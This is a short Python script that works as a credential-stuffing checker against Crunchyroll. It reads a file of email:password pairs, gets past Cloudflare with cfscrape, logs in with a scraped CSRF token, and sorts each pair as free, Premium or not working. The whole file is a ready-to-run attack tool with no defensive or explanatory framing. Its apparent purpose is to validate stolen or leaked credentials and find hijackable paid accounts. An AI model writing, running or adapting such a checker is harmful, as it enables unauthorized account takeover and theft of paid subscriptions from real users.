import cfscrape
from bs4 import BeautifulSoup

def check(user, passw):
    session = cfscrape.create_scraper()
    login_page = session.get('https://www.crunchyroll.com/login')

    login_soup = BeautifulSoup(login_page.text, 'html5lib')
    csrftok = login_soup.find(id='login_form__token')['value']

    session.post('https://www.crunchyroll.com/login',
                 data={'login_form[name]': user,
                       'login_form[password]': passw,
                       'login_form[redirect_url]': '/',
                       'login_form[_token]': csrftok})

    membership = session.get('https://www.crunchyroll.com/acct/membership')
    member_soup = BeautifulSoup(membership.text, 'html5lib')

    if member_soup.title.get_text().strip() == 'Crunchyroll -   Account Management':
        if member_soup.find(class_='acct-membership-status').contents[1].find('td').get_text().strip() == 'Free':
            print('free:{}'.format(user + ':' + passw))
        else:
            print('Premium:{}'.format(user + ':' + passw))
    else:
        print('not working:{}'.format(user + ':' + passw))

file_path = input("Enter the path to the Crunchyroll accounts file (email:password per line): ").strip()

with open(file_path, 'r', encoding='utf-8') as s:
    for line in s:
        if ':' in line:
            users, passwords = line.strip().split(':', 1)
            check(users.strip(), passwords.strip())